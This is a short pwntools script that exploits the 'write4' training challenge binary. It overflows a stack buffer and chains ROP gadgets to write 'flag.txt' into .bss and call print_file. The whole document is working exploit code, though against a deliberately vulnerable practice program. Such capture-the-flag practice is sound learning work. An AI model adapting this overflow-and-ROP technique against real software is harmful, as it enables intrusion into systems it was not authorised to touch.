from pwn import *

binary = './write4'
elf = context.binary= ELF(binary)
context.log_level='debug'

flag= b"flag.txt"
bss = 0x0000000000601038 + 8 # bss
POP = 0x0000000000400690 # pop r14 ; pop r15 ; ret
MOV = 0x0000000000400628 # mov qword ptr [r14], r15 ; ret
POP_RDI = 0x0000000000400693 # pop rdi ; ret
RET =  0x00000000004004e6 # ret

payload = flat(
     b"A" * 40 ,
     RET ,
     POP,
     bss,
     flag,
     MOV,
     POP_RDI,
     bss,
     elf.plt['print_file']
)
p= process()

p.recvuntil(b">")
p.sendline(payload)


p.interactive()
